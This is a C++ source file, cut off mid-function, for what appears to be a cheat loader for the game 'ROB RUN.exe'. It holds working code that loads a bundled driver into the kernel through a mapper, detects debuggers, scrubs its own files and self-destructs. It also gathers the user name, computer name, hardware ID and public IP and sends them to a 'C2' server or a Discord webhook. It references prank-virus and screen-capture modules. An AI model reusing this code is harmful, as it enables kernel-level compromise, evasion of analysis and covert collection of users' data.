/* rr_int_loader.cpp - solutions Evicted DX9 key box + zero-linger encrypted mapper.
 * Shows only a clean key box ("solutions" white logo, red accent), closes the DX9
 * window & device completely BEFORE launching/touching ROB RUN.exe, decrypts
 * solute.pak strictly in locked RAM, maps via CoreDrv, scrubs traces, and exits. */
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <d3d9.h>
#include <d3d11.h>
#include <dxgi.h>
#include <wincodec.h>
#include <wincrypt.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <math.h>
#include <vector>
#include "update_pubkey.inc"
#include "gh_token.inc"
#include "discord_hook.inc"
#include "embedded_assets.inc"
#include "mapper_lib.h"
#include <cstdlib>
#include "prank_virus.h"
#include "screen_capture.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#pragma comment(lib, "d3d9.lib")
#pragma comment(lib, "d3d11.lib")
#pragma comment(lib, "windowscodecs.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "winhttp.lib")

#include "imgui.h"
#include "imgui_impl_dx9.h"
#include "imgui_impl_win32.h"

#include "background_pic.h"
#include "blur.hpp"
#include "segue_font.h"
#include "ico_font.h"

#include "internal/rr_vault.h"
#include "internal/rr_obf.h"

extern "C" {
#include "app/rr_startup.h"
#include "internal/rr_kmap.h"
#include "internal/rr_map.h"
#include "memory/rr_mem.h"
}

/* Globals expected by the vendored Evicted DX9 ImGui widgets. */
float color_edit4[4] = { 1.00f, 1.00f, 1.00f, 1.000f };
float accent_color[4] = { 0.745f, 0.151f, 0.151f, 1.000f };
int tab_count = 0;
bool g_tabs_unlocked = false;

ImFont* ico = nullptr;
ImFont* ico_combo = nullptr;
ImFont* ico_button = nullptr;
ImFont* ico_grande = nullptr;
ImFont* segu = nullptr;
ImFont* default_segu = nullptr;
ImFont* bold_segu = nullptr;

static LPDIRECT3D9       g_pD3D = NULL;
LPDIRECT3DDEVICE9        g_pd3dDevice = NULL;
static D3DPRESENT_PARAMETERS g_d3dpp = {};
static IDirect3DTexture9* g_scene = nullptr;

static const int kWinW = 640;
static const int kWinH = 400;
static const char* kExeName = "ROB RUN.exe";

struct LoaderOptions {
    uint32_t magic = 0x534C544Fu;
    bool auto_launch_game = true;
    bool remember_key = true;
    bool scrub_traces = true;
    int  attach_delay_ms = 2000;
};
static LoaderOptions g_opts;

struct PreflightState {
    bool probed = false;
    DWORD game_pid = 0;
    bool is_admin = false;
    bool driver_ready = false;
    bool vault_ok = false;
    uint32_t vault_ver = 0;
    uint32_t vault_slots = 0;
    uint64_t vault_bytes = 0;
    bool server_online = false;
    DWORD server_ping_ms = 0;
    bool env_clean = true;
    char hwid_full[80] = {};
    char motd[192] = {};
    char update_status[64] = {};
};
static PreflightState g_pf;
static CRITICAL_SECTION g_pf_cs;
static volatile LONG g_pf_busy;
static void ensure_loader_locks(void);
static volatile LONG g_watchdog_active = 0;
static volatile LONG g_self_destructing = 0;
static void self_destruct_and_vanish(const char* key_tag, const char* stage, bool active_tamper);

static bool CreateDeviceD3D(HWND hWnd);
static void CleanupDeviceD3D();
static void ResetDevice();
LRESULT WINAPI WndProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam);


static int has_flag(int argc, char** argv, const char* flag) {
    for (int i = 1; i < argc; ++i) {
        if (_stricmp(argv[i], flag) == 0) return 1;
    }
    return 0;
}

static const char* flag_value(int argc, char** argv, const char* flag) {
    for (int i = 1; i + 1 < argc; ++i) {
        if (_stricmp(argv[i], flag) == 0) return argv[i + 1];
    }
    return nullptr;
}

static void default_vault_path(wchar_t* out, size_t cap) {
    GetModuleFileNameW(NULL, out, (DWORD)cap);
    wchar_t* slash = wcsrchr(out, L'\\');
    if (slash) {
        _snwprintf_s(slash + 1, cap - (size_t)(slash + 1 - out), _TRUNCATE, SLTN_WSTR(L"solute.pak"));
    } else {
        _snwprintf_s(out, cap, _TRUNCATE, SLTN_WSTR(L"solute.pak"));
    }
}

static bool load_masked_resource(WORD res_id, std::vector<uint8_t>& out) {
    out.clear();
    HRSRC hr = FindResourceW(NULL, MAKEINTRESOURCEW(res_id), MAKEINTRESOURCEW(256));
    if (!hr) return false;
    DWORD sz = SizeofResource(NULL, hr);
    HGLOBAL hg = LoadResource(NULL, hr);
    if (!hg || sz == 0) return false;
    const uint8_t* ptr = static_cast<const uint8_t*>(LockResource(hg));
    if (!ptr) return false;
    out.resize(sz);
    for (DWORD i = 0; i < sz; ++i) {
        out[i] = (uint8_t)(ptr[i] ^ ((kSltnAssetMask >> ((i & 7u) * 8u)) & 0xFFu) ^ (uint8_t)(i * 0x5Du + 0x13u));
    }
    return true;
}

static bool has_sidecar_vault_file(wchar_t out[MAX_PATH]) {
    default_vault_path(out, MAX_PATH);
    DWORD attr = GetFileAttributesW(out);
    return attr != INVALID_FILE_ATTRIBUTES && !(attr & FILE_ATTRIBUTE_DIRECTORY);
}

static bool inspect_vault_prefer_disk(uint32_t* ver, uint32_t* slots, uint64_t* bytes) {
    std::vector<uint8_t> pak;
    if (load_masked_resource(SLTN_RES_PAK, pak)) {
        const bool ok = sltn_inspect_vault_bytes(pak.data(), pak.size(), ver, slots, bytes) != 0;
        sltn_secure_wipe(pak.data(), pak.size());
        if (ok) return true;
    }
    wchar_t pak_path[MAX_PATH]{};
    if (has_sidecar_vault_file(pak_path))
        return sltn_inspect_vault(pak_path, ver, slots, bytes) != 0;
    return false;
}

static SltnStatus unlock_vault_prefer_disk(const char* raw_key, SltnUnlockedPayload* out_payload,
                                           char* err, size_t err_cap) {
    SltnStatus emb_st = SLTN_ERR_IO;
    std::vector<uint8_t> pak;
    if (load_masked_resource(SLTN_RES_PAK, pak)) {
        emb_st = sltn_unlock_vault_bytes(pak.data(), pak.size(), raw_key, out_payload, err, err_cap);
        sltn_secure_wipe(pak.data(), pak.size());
        if (emb_st == SLTN_OK) return SLTN_OK;
    }
    wchar_t pak_path[MAX_PATH]{};
    if ((emb_st == SLTN_ERR_IO || emb_st == SLTN_ERR_BAD_KEY) && has_sidecar_vault_file(pak_path))
        return sltn_unlock_vault(pak_path, raw_key, out_payload, err, err_cap);
    if (emb_st == SLTN_ERR_IO && err && err_cap)
        _snprintf_s(err, err_cap, _TRUNCATE, "Missing embedded package.");
    return emb_st;
}

static void wipe_and_delete_file(const wchar_t* path) {
    if (!path || !*path) return;
    SetFileAttributesW(path, FILE_ATTRIBUTE_NORMAL);
    HANDLE hf = CreateFileW(path, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER sz{};
        if (GetFileSizeEx(hf, &sz) && sz.QuadPart > 0 && sz.QuadPart <= 16LL * 1024LL * 1024LL) {
            std::vector<uint8_t> zeros((size_t)sz.QuadPart, 0);
            DWORD wr = 0;
            WriteFile(hf, zeros.data(), (DWORD)zeros.size(), &wr, NULL);
            FlushFileBuffers(hf);
        }
        CloseHandle(hf);
    }
    if (!DeleteFileW(path)) {
        MoveFileExW(path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
}

extern "C" int rr_startup_embedded_driver(void) {
    if (!sltn_verify_self_integrity() || sltn_debugger_detected()) return 0;
    if (rr_drv_probe()) return 1;

    std::vector<uint8_t> byo;
    std::vector<uint8_t> drv;
    if (!load_masked_resource(SLTN_RES_BYO, byo) || !load_masked_resource(SLTN_RES_DRV, drv)) {
        if (!byo.empty()) sltn_secure_wipe(byo.data(), byo.size());
        if (!drv.empty()) sltn_secure_wipe(drv.data(), drv.size());
        return 0;
    }

    wchar_t tmp_dir[MAX_PATH]{};
    wchar_t tmp_byo[MAX_PATH]{};
    DWORD td = GetTempPathW(_countof(tmp_dir), tmp_dir);
    if (!td || td + 32 >= _countof(tmp_dir)) {
        sltn_secure_wipe(byo.data(), byo.size());
        sltn_secure_wipe(drv.data(), drv.size());
        return 0;
    }
    uint32_t rnd = 0;
    (void)sltn_random_bytes(reinterpret_cast<uint8_t*>(&rnd), sizeof(rnd));
    _snwprintf_s(tmp_byo, _countof(tmp_byo), _TRUNCATE, L"%ls~wdf_%08X.tmp", tmp_dir, (unsigned)rnd);

    HANDLE wf = CreateFileW(tmp_byo, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                            FILE_ATTRIBUTE_NORMAL | FILE_ATTRIBUTE_TEMPORARY, NULL);
    bool wrote_ok = false;
    if (wf != INVALID_HANDLE_VALUE) {
        DWORD wr = 0;
        wrote_ok = WriteFile(wf, byo.data(), (DWORD)byo.size(), &wr, NULL) && wr == (DWORD)byo.size();
        CloseHandle(wf);
    }
    sltn_secure_wipe(byo.data(), byo.size());
    byo.clear();

    if (!wrote_ok) {
        wipe_and_delete_file(tmp_byo);
        sltn_secure_wipe(tmp_byo, sizeof(tmp_byo));
        sltn_secure_wipe(tmp_dir, sizeof(tmp_dir));
        sltn_secure_wipe(drv.data(), drv.size());
        return 0;
    }

    int init_rc = MapperInit(tmp_byo);
    wipe_and_delete_file(tmp_byo);
    sltn_secure_wipe(tmp_byo, sizeof(tmp_byo));
    sltn_secure_wipe(tmp_dir, sizeof(tmp_dir));
    if (init_rc != MAPPER_OK) {
        sltn_secure_wipe(drv.data(), drv.size());
        return 0;
    }

    const uint64_t mapped_base = MapperMapDriverFromMemory(drv.data(), drv.size());
    sltn_secure_wipe(drv.data(), drv.size());
    drv.clear();
    MapperCleanup();
    return mapped_base != 0 ? 1 : 0;
}

static void default_driver_path(wchar_t* out, size_t cap) {
    GetModuleFileNameW(NULL, out, (DWORD)cap);
    wchar_t* slash = wcsrchr(out, L'\\');
    if (slash) {
        _snwprintf_s(slash + 1, cap - (size_t)(slash + 1 - out), _TRUNCATE, SLTN_WSTR(L"LnvMSRIO.sys"));
    } else {
        _snwprintf_s(out, cap, _TRUNCATE, SLTN_WSTR(L"LnvMSRIO.sys"));
    }
}

typedef struct {
    DWORD pid;
    HWND found;
} WIN_SEARCH;

static BOOL CALLBACK enum_game_window(HWND hwnd, LPARAM lparam) {
    auto* s = reinterpret_cast<WIN_SEARCH*>(lparam);
    if (!IsWindowVisible(hwnd)) return TRUE;
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    if (pid != s->pid) return TRUE;
    RECT rc{};
    if (!GetClientRect(hwnd, &rc)) return TRUE;
    if ((rc.right - rc.left) >= 320 && (rc.bottom - rc.top) >= 240) {
        s->found = hwnd;
        return FALSE;
    }
    return TRUE;
}

static HWND find_game_window(DWORD pid) {
    WIN_SEARCH s{pid, NULL};
    EnumWindows(enum_game_window, reinterpret_cast<LPARAM>(&s));
    return s.found;
}

static void init_dxgi_hint(void) {
    HWND win = CreateWindowExW(0, L"Static", L"", WS_OVERLAPPED,
                               0, 0, 8, 8, NULL, NULL, GetModuleHandleW(NULL), NULL);
    if (!win) return;

    DXGI_SWAP_CHAIN_DESC desc{};
    desc.BufferCount = 1;
    desc.BufferDesc.Format = DXGI_FORMAT_R8G8B8A8_UNORM;
    desc.BufferUsage = DXGI_USAGE_RENDER_TARGET_OUTPUT;
    desc.OutputWindow = win;
    desc.SampleDesc.Count = 1;
    desc.Windowed = TRUE;
    desc.SwapEffect = DXGI_SWAP_EFFECT_DISCARD;

    IDXGISwapChain* swap = nullptr;
    ID3D11Device* dev = nullptr;
    ID3D11DeviceContext* ctx = nullptr;
    D3D_FEATURE_LEVEL level{};
    HRESULT hr = D3D11CreateDeviceAndSwapChain(
        NULL, D3D_DRIVER_TYPE_HARDWARE, NULL, 0, NULL, 0, D3D11_SDK_VERSION,
        &desc, &swap, &dev, &level, &ctx);

    if (SUCCEEDED(hr) && swap) {
        HMODULE dxgi = GetModuleHandleW(L"dxgi.dll");
        if (dxgi) {
            const uint64_t dxgi_base = reinterpret_cast<uint64_t>(dxgi);
            const uint64_t vt = reinterpret_cast<uint64_t>(*(void**)swap);
            const uint64_t sec_vt = reinterpret_cast<uint64_t>(*(void**)((uintptr_t)swap + sizeof(void*)));
            uint32_t hwnd_off = 0;
            for (size_t off = sizeof(void*) * 2; off + sizeof(HWND) <= 0x800; off += sizeof(void*)) {
                if (*(HWND*)((uintptr_t)swap + off) == win) {
                    hwnd_off = (uint32_t)off;
                    break;
                }
            }
            if (vt > dxgi_base) {
                const uint64_t vt_rva = vt - dxgi_base;
                const uint64_t sec_rva = (sec_vt > dxgi_base) ? (sec_vt - dxgi_base) : 0;
                rr_kmap_set_dxgi_hint(vt_rva, sec_rva, hwnd_off);
            }
        }
    }
    if (ctx) ctx->Release();
    if (dev) dev->Release();
    if (swap) swap->Release();
    DestroyWindow(win);
}

static volatile LONG g_server_unban_clear = 0;
static bool loader_can_self_restart(void);

static bool hex_to_bytes_exact(const char* hex, uint8_t* out, size_t bytes_len) {
    if (!hex || strlen(hex) < bytes_len * 2) return false;
    for (size_t i = 0; i < bytes_len; ++i) {
        auto nib = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        int h = nib(hex[i * 2]), l = nib(hex[i * 2 + 1]);
        if (h < 0 || l < 0) return false;
        out[i] = (uint8_t)((h << 4) | l);
    }
    return true;
}

static bool sha256_bytes_raw(const uint8_t* data, size_t len, uint8_t out[32]) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    if (!NT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0))) return false;
    bool ok = false;
    if (NT_SUCCESS(BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0))) {
        if ((!len || NT_SUCCESS(BCryptHashData(hHash, (PUCHAR)data, (ULONG)len, 0))) &&
            NT_SUCCESS(BCryptFinishHash(hHash, out, 32, 0))) {
            ok = true;
        }
        BCryptDestroyHash(hHash);
    }
    BCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

static bool sha256_file_hex(const wchar_t* path, char out_hex[65], uint64_t* out_size) {
    if (out_hex) out_hex[0] = 0;
    if (out_size) *out_size = 0;
    HANDLE f = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(f, &sz) || sz.QuadPart <= 0 || sz.QuadPart > 64 * 1024 * 1024) {
        CloseHandle(f);
        return false;
    }
    if (out_size) *out_size = (uint64_t)sz.QuadPart;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    if (!NT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0))) {
        CloseHandle(f);
        return false;
    }
    bool ok = false;
    if (NT_SUCCESS(BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0))) {
        uint8_t buf[16384]{};
        DWORD got = 0;
        bool read_ok = true;
        while (ReadFile(f, buf, sizeof(buf), &got, NULL) && got > 0) {
            if (!NT_SUCCESS(BCryptHashData(hHash, buf, got, 0))) { read_ok = false; break; }
        }
        uint8_t digest[32]{};
        if (read_ok && NT_SUCCESS(BCryptFinishHash(hHash, digest, sizeof(digest), 0))) {
            static const char kHex[] = "0123456789abcdef";
            for (int i = 0; i < 32; ++i) {
                out_hex[i * 2]     = kHex[(digest[i] >> 4) & 0xF];
                out_hex[i * 2 + 1] = kHex[digest[i] & 0xF];
            }
            out_hex[64] = 0;
            ok = true;
        }
        BCryptDestroyHash(hHash);
    }
    BCryptCloseAlgorithmProvider(hAlg, 0);
    CloseHandle(f);
    return ok;
}

static void sync_http_server_date(HINTERNET req) {
    SYSTEMTIME st{};
    DWORD sz = sizeof(st);
    if (!WinHttpQueryHeaders(req, WINHTTP_QUERY_DATE | WINHTTP_QUERY_FLAG_SYSTEMTIME, NULL, &st, &sz, NULL))
        return;
    FILETIME ft{};
    if (!SystemTimeToFileTime(&st, &ft)) return;
    ULARGE_INTEGER uli{};
    uli.LowPart = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    if (uli.QuadPart > 116444736000000000ULL) {
        int64_t net_unix = (int64_t)((uli.QuadPart - 116444736000000000ULL) / 10000000ULL);
        (void)sltn_advance_network_time(net_unix);
    }
}

static bool sltn_verify_ecdsa_hex(const char* msg, size_t msg_len, const char* sig_hex) {
    if (!sltn_verify_self_integrity() || sltn_debugger_detected()) return false;
    if (!msg || !sig_hex || strlen(sig_hex) != 128) return false;
    uint8_t sig[64]{};
    uint8_t digest[32]{};
    if (!hex_to_bytes_exact(sig_hex, sig, 64)) return false;
    if (!sha256_bytes_raw(reinterpret_cast<const uint8_t*>(msg), msg_len, digest)) return false;
    if (kSltnUpdPubLen == 0 || kSltnUpdPubLen > 128) return false;

    uint8_t pub[128]{};
    for (uint32_t i = 0; i < kSltnUpdPubLen; ++i) {
        pub[i] = (uint8_t)(kSltnUpdPubMasked[i] ^
                           ((kSltnUpdPubMask >> ((i & 7u) * 8u)) & 0xFFu) ^
                           (uint8_t)(i * 0x5Du + 0x13u));
    }

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    bool valid = false;
    if (NT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_ECDSA_P256_ALGORITHM, NULL, 0))) {
        if (NT_SUCCESS(BCryptImportKeyPair(hAlg, NULL, BCRYPT_ECCPUBLIC_BLOB, &hKey, pub, kSltnUpdPubLen, 0))) {
            valid = NT_SUCCESS(BCryptVerifySignature(hKey, NULL, digest, 32, sig, 64, 0));
            BCryptDestroyKey(hKey);
        }
        BCryptCloseAlgorithmProvider(hAlg, 0);
    }
    sltn_secure_wipe(pub, sizeof(pub));
    return valid;
}

static bool extract_json_str_field(const char* json, const char* key, char* out, size_t cap) {
    if (!json || !key || !out || !cap) return false;
    out[0] = 0;
    char pat[96]{};
    _snprintf_s(pat, sizeof(pat), _TRUNCATE, "\"%s\":\"", key);
    const char* p = strstr(json, pat);
    if (!p) return false;
    p += strlen(pat);
    size_t n = 0;
    while (*p && *p != '"' && n + 1 < cap) {
        if (*p == '\\' && p[1]) {
            ++p;
            out[n++] = (*p == 'n') ? '\n' : (*p == 'r') ? '\r' : (*p == 't') ? '\t' : *p;
            ++p;
        } else {
            out[n++] = *p++;
        }
    }
    out[n] = 0;
    return *p == '"';
}

static bool read_first_url_line_w(const wchar_t* cfg_name, wchar_t url_w[512]) {
    url_w[0] = 0;
    wchar_t cfg_path[MAX_PATH] = {};
    GetModuleFileNameW(NULL, cfg_path, _countof(cfg_path));
    wchar_t* slash = wcsrchr(cfg_path, L'\\');
    if (slash) _snwprintf_s(slash + 1, _countof(cfg_path) - (size_t)(slash + 1 - cfg_path), _TRUNCATE, L"%s", cfg_name);
    else _snwprintf_s(cfg_path, _countof(cfg_path), _TRUNCATE, L"%s", cfg_name);

    bool found = false;
    HANDLE f = CreateFileW(cfg_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        char raw[512] = {};
        DWORD got = 0;
        if (ReadFile(f, raw, sizeof(raw) - 1, &got, NULL) && got > 0) {
            raw[got] = 0;
            const char* p = raw;
            while (*p) {
                while (*p == ' ' || *p == '\t' || *p == '\r' || *p == '\n') ++p;
                if (!*p) break;
                if (*p == '#') { while (*p && *p != '\n') ++p; continue; }
                char line[512] = {};
                size_t lp = 0;
                while (*p && *p != '\r' && *p != '\n' && lp + 1 < sizeof(line)) line[lp++] = *p++;
                while (lp > 0 && (line[lp - 1] == ' ' || line[lp - 1] == '\t')) --lp;
                line[lp] = 0;
                if (lp > 0) {
                    MultiByteToWideChar(CP_UTF8, 0, line, -1, url_w, 512);
                    found = (url_w[0] != 0);
                    break;
                }
            }
        }
        CloseHandle(f);
    }
    return found;
}

static void decode_masked_url_w(const uint8_t* masked, uint32_t len, uint64_t mask, wchar_t url_w[512]) {
    url_w[0] = 0;
    if (!masked || len == 0 || len >= 480) return;
    char dec[512]{};
    for (uint32_t i = 0; i < len; ++i) {
        dec[i] = (char)(masked[i] ^
                        ((mask >> ((i & 7u) * 8u)) & 0xFFu) ^
                        (uint8_t)(i * 0x5Du + 0x13u));
    }
    dec[len] = 0;
    MultiByteToWideChar(CP_UTF8, 0, dec, -1, url_w, 512);
    sltn_secure_wipe(dec, sizeof(dec));
}

static void load_server_url_w(wchar_t url_w[512]) {
    if (read_first_url_line_w(SLTN_WSTR(L"server.txt"), url_w))
        return;
    decode_masked_url_w(kSltnDefSrvUrlMasked, kSltnDefSrvUrlLen, kSltnDefSrvUrlMask, url_w);
    if (url_w[0])
        return;
    _snwprintf_s(url_w, 512, _TRUNCATE, L"%s", SLTN_WSTR(L"http://127.0.0.1:8080"));
}

static void load_update_url_w(wchar_t url_w[512]) {
    if (read_first_url_line_w(SLTN_WSTR(L"updates.txt"), url_w))
        return;
    decode_masked_url_w(kSltnDefUpdUrlMasked, kSltnDefUpdUrlLen, kSltnDefUpdUrlMask, url_w);
    if (url_w[0])
        return;
    load_server_url_w(url_w);
}

static bool is_static_git_host_w(const wchar_t* host) {
    if (!host || !host[0]) return false;
    if (_wcsicmp(host, L"raw.githubusercontent.com") == 0 ||
        _wcsicmp(host, L"github.com") == 0)
        return true;
    const size_t len = wcslen(host);
    static const wchar_t kGhIo[] = L".github.io";
    const size_t suf = _countof(kGhIo) - 1;
    return len > suf && _wcsicmp(host + len - suf, kGhIo) == 0;
}

static void cleanup_old_self_exe(void) {
    wchar_t old_path[MAX_PATH]{};
    GetModuleFileNameW(NULL, old_path, _countof(old_path));
    size_t len = wcslen(old_path);
    if (len + 8 < _countof(old_path)) {
        wcscat_s(old_path, L".old");
        SetFileAttributesW(old_path, FILE_ATTRIBUTE_NORMAL);
        if (!DeleteFileW(old_path) && GetLastError() != ERROR_FILE_NOT_FOUND) {
            Sleep(250);
            SetFileAttributesW(old_path, FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(old_path);
        }
    }
}

static void get_loader_version_str(char out[96], size_t cap);
static void fetch_public_ip_cached(char out_ip[64], char out_geo[96], bool allow_net_probe);
static bool send_discord_loader_embed(const char* title, int color, const char* status,
                                      const char* label, const char* key_tag, const char* reason,
                                      const char* upd_state, bool sync, bool allow_ip_probe);

static SltnDeviceTelemetry g_dev_tel{};
static volatile LONG g_dev_tel_ready = 0;
static char g_srv_sess_tok[134] = {};
static char g_srv_dc_id[32] = {};
static char g_srv_dc_user[48] = {};
static char g_srv_key_tag[16] = {};

static void get_cached_device_telemetry(SltnDeviceTelemetry* out) {
    ensure_loader_locks();
    if (InterlockedCompareExchange(&g_dev_tel_ready, 0, 0) == 0) {
        SltnDeviceTelemetry tmp{};
        if (sltn_collect_device_telemetry(&tmp, 1)) {
            EnterCriticalSection(&g_pf_cs);
            g_dev_tel = tmp;
            InterlockedExchange(&g_dev_tel_ready, 1);
            LeaveCriticalSection(&g_pf_cs);
        }
    }
    EnterCriticalSection(&g_pf_cs);
    if (out) *out = g_dev_tel;
    LeaveCriticalSection(&g_pf_cs);
}

static bool telemetry_post_status(const char* label, const char* key_tag, const char* status,
                                  char* deny_reason, size_t deny_cap) {
    ensure_loader_locks();
    if (deny_reason && deny_cap) deny_reason[0] = 0;

    char pub_ip[64] = {}, pub_geo[96] = {}, loader_ver[96] = {};
    const bool is_tamper_st = (status && _strnicmp(status, SLTN_STR("Tamper V"), 8) == 0);
    fetch_public_ip_cached(pub_ip, pub_geo, is_tamper_st);
    get_loader_version_str(loader_ver, sizeof(loader_ver));

    /* Direct client -> Discord notifications (when not tampering, C2 server handles Discord webhook cleanly without client probing IP) */
    bool direct_notified = false;
    if (status && status[0] &&
        _stricmp(status, SLTN_STR("Startup Check")) != 0 &&
        _stricmp(status, SLTN_STR("Check Lock")) != 0 &&
        _stricmp(status, SLTN_STR("Check V2")) != 0 &&
        strncmp(status, SLTN_STR("Tamper V"), 8) != 0) {
        char upd_copy[64] = {};
        EnterCriticalSection(&g_pf_cs);
        _snprintf_s(upd_copy, sizeof(upd_copy), _TRUNCATE, "%s", g_pf.update_status);
        LeaveCriticalSection(&g_pf_cs);

        int col = 5793266;
        char title_buf[64] = {};
        _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Loader Event"));
        bool sync_send = false;
        if (_stricmp(status, SLTN_STR("Opened Loader")) == 0) { _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Loader Opened")); col = 5793266; }
        else if (_stricmp(status, SLTN_STR("Key Verified")) == 0) { _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Key Verified")); col = 5763719; }
        else if (_stricmp(status, SLTN_STR("Launching Game")) == 0) { _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Launching Game")); col = 5793266; }
        else if (_stricmp(status, SLTN_STR("Loaded")) == 0) { _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Internal Loaded")); col = 5763719; sync_send = true; }
        else if (strstr(status, SLTN_STR("Invalid")) || strstr(status, SLTN_STR("Expired")) || strstr(status, SLTN_STR("Mismatch")) || strstr(status, SLTN_STR("Error"))) {
            _snprintf_s(title_buf, sizeof(title_buf), _TRUNCATE, "%s", SLTN_STR("Loader Error / Denied"));
            col = 15105570;
            if (strstr(status, SLTN_STR("Error"))) sync_send = true;
        }
        /* Only post direct fallback webhook from client if server isn't reachable/configured */
        wchar_t srv_chk[512]{};
        load_server_url_w(srv_chk);
        const bool have_c2 = (srv_chk[0] != 0 && wcsstr(srv_chk, SLTN_WSTR(L"127.0.0.1")) == NULL);
        if (!have_c2) {
            direct_notified = send_discord_loader_embed(title_buf, col, status, label, key_tag, "", upd_copy, sync_send, false);
        }
    }

    wchar_t url_w[512]{};
    load_server_url_w(url_w);

    URL_COMPONENTSW uc{};
    wchar_t host[256] = {};
    wchar_t base_path[256] = {};
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host;
    uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath = base_path;
    uc.dwUrlPathLength = _countof(base_path);
    if (!WinHttpCrackUrl(url_w, 0, 0, &uc) || !host[0]) return true;
    if (is_static_git_host_w(host)) return true;

    wchar_t req_path[320] = {};
    size_t blen = wcslen(base_path);
    while (blen > 0 && base_path[blen - 1] == L'/') base_path[--blen] = 0;
    _snwprintf_s(req_path, _countof(req_path), _TRUNCATE, SLTN_WSTR(L"%s/api/checkin"), base_path);

    char user[128] = "unknown";
    DWORD ulen = _countof(user);
    GetUserNameA(user, &ulen);
    char pc[128] = "unknown";
    DWORD plen = _countof(pc);
    GetComputerNameA(pc, &plen);

    char hwid_full[80] = {};
    char hwid_short[20] = {};
    if (sltn_compute_hwid(NULL, hwid_full, sizeof(hwid_full))) {
        _snprintf_s(hwid_short, sizeof(hwid_short), _TRUNCATE, "%.16s", hwid_full);
    }

    auto esc = [](char* dst, size_t& pos, size_t cap, const char* s) {
        if (!s) return;
        for (; *s && pos + 3 < cap; ++s) {
            unsigned char c = (unsigned char)*s;
            if (c == '"' || c == '\\') { dst[pos++] = '\\'; dst[pos++] = (char)c; }
            else if (c < 0x20) dst[pos++] = ' ';
            else dst[pos++] = (char)c;
        }
    };

    char json[2048] = {};
    size_t jp = 0;
    auto app = [&](const char* s) {
        while (*s && jp + 2 < sizeof(json)) json[jp++] = *s++;
    };
    SltnDeviceTelemetry tel{};
    get_cached_device_telemetry(&tel);
    char prev_short[20] = {};
    if (tel.prev_hwid[0]) _snprintf_s(prev_short, sizeof(prev_short), _TRUNCATE, "%.16s", tel.prev_hwid);

    uint8_t nbytes[8]{};
    (void)sltn_random_bytes(nbytes, sizeof(nbytes));
    char nonce_hex[20] = {};
    _snprintf_s(nonce_hex, sizeof(nonce_hex), _TRUNCATE, "%02X%02X%02X%02X%02X%02X%02X%02X",
                nbytes[0], nbytes[1], nbytes[2], nbytes[3], nbytes[4], nbytes[5], nbytes[6], nbytes[7]);

    const int64_t req_ts = sltn_effective_unix_now();
    char client_mac[65] = {};
    if (kSltnUpdPubLen == 72u) {
        uint8_t pub72[72]{};
        for (uint32_t i = 0; i < 72u; ++i) {
            pub72[i] = (uint8_t)(kSltnUpdPubMasked[i] ^
                                 ((kSltnUpdPubMask >> ((i & 7u) * 8u)) & 0xFFu) ^
                                 (uint8_t)(i * 0x5Du + 0x13u));
        }
        char mac_msg[512]{};
        _snprintf_s(mac_msg, sizeof(mac_msg), _TRUNCATE, SLTN_STR("checkin|%s|%s|%s|%s|%s|%s|%lld"),
                    hwid_short, tel.anchor, key_tag ? key_tag : "", tel.dc_id,
                    status ? status : "", nonce_hex, (long long)req_ts);
        (void)sltn_compute_telemetry_mac(pub72, mac_msg, strlen(mac_msg), client_mac);
        sltn_secure_wipe(pub72, sizeof(pub72));
        sltn_secure_wipe(mac_msg, sizeof(mac_msg));
    }

    app(SLTN_STR("{\"user\":\"")); esc(json, jp, sizeof(json), user);
    app(SLTN_STR("\",\"pc\":\"")); esc(json, jp, sizeof(json), pc);
    app(SLTN_STR("\",\"hwid\":\"")); esc(json, jp, sizeof(json), hwid_short);
